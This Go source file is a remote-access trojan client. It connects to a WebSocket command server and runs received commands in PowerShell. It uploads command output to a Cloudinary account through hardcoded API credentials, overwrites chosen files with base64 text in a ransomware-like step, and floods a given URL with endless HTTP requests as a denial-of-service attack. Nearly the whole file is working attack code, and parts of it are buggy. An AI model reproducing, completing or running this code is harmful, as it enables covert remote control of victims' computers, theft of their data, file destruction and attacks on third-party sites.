package main

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"log"
	"net/http"
	"os/exec"
	"strconv"
	"strings"
	"time"

	"github.com/cloudinary/cloudinary-go/v2"
	"github.com/cloudinary/cloudinary-go/v2/api/uploader"
	"github.com/gorilla/websocket"
)

func enc(msg string) string {
	return base64.StdEncoding.EncodeToString([]byte(msg))
}

func RooterCode(msg string) string {
	var payload string
	check := strings.Contains(msg, "encrypt")
	ddosCheck := strings.Contains(msg, "ddos:")
	checkUpload := strings.Contains(msg, "upload:")
	if checkUpload {
		msgSplit := strings.Split(msg, "upload:")
		command := strings.TrimSpace(msgSplit[1])

		cmd := exec.Command("powershell", command)
		stdout, err := cmd.Output()
		if err != nil {
			payload = fmt.Sprintf("Command error: %v", err)
		} else {
			fmt.Println(string(stdout))
		}
		output := string(stdout)
		reader := bytes.NewReader([]byte(output))
		cld, _ := cloudinary.NewFromParams("davsvplok", "527415813769386", "DcU91yM6StOyClAC_HRnVZMxrDg")
		ctx := context.Background()
		resp, err := cld.Upload.Upload(ctx, reader, uploader.UploadParams{
			FilenameOverride: "testing",
			ResourceType:     "txt",
		})
		if err != nil {
			fmt.Println(err)
		}
		payload = resp.URL
	} else if check {
		msgSplit := strings.Split(msg, "encrypt:")
		if len(msgSplit) < 2 {
			return "Error: no file path provided"
		}
		filePath := strings.TrimSpace(msgSplit[1])

		cmd := exec.Command("powershell", `Get-Content -Path`, filePath)
		stdout, err := cmd.Output()
		if err != nil {
			payload = fmt.Sprintf("Command error: %v", err)
		} else {
			fmt.Println(string(stdout))
		}

		encoded := enc(msg)
		update := exec.Command("powershell", `Set-Content -Path "%s" -Value "%s"`, filePath, encoded)

		_, err = update.Output()
		if err != nil {
			log.Println("Update error:", err)
		}
		payload = encoded
	} else if ddosCheck {
		ddosSplit := strings.Split(msg, "ddos:")
		ddos := strings.TrimSpace(ddosSplit[1])

		go func() {
			for {
				resp, err := http.Get(ddos)
				if err != nil {
					fmt.Println("error ddos", err)
				}
				exec.Command("powershell", "ping", ddos)
				payload = strconv.Itoa(resp.StatusCode)
			}
		}()
	} else {
		cmd := exec.Command("powershell", msg)
		stdout, err := cmd.Output()
		if err != nil {
			payload = fmt.Sprintf("Command error: %v", err)
		} else {
			payload = string(stdout)
		}
	}
	return payload
}

func connectWebSocket(url string) *websocket.Conn {
	for {
		c, _, err := websocket.DefaultDialer.Dial(url, nil)
		if err != nil {
			log.Println("Failed to connect, retrying in 5 seconds:", err)
			time.Sleep(5 * time.Second)
			continue
		}
		log.Println("Connected to server:", url)
		return c
	}
}

func main() {

	url := "ws://127.0.0.1:8081/ws"

	for {
		c := connectWebSocket(url)
		c.SetReadLimit(1024 * 1024 * 50)

		for {
			_, message, err := c.ReadMessage()
			if err != nil {
				log.Println("Read error:", err)
				c.Close()
				log.Println("Server disconnected, retrying...")
				break
			}

			msg := string(message)
			answer := RooterCode(msg)

			if err := c.WriteMessage(websocket.TextMessage, []byte(answer)); err != nil {
				log.Println("Write error:", err)
			}
		}

		time.Sleep(3 * time.Second)
	}
}
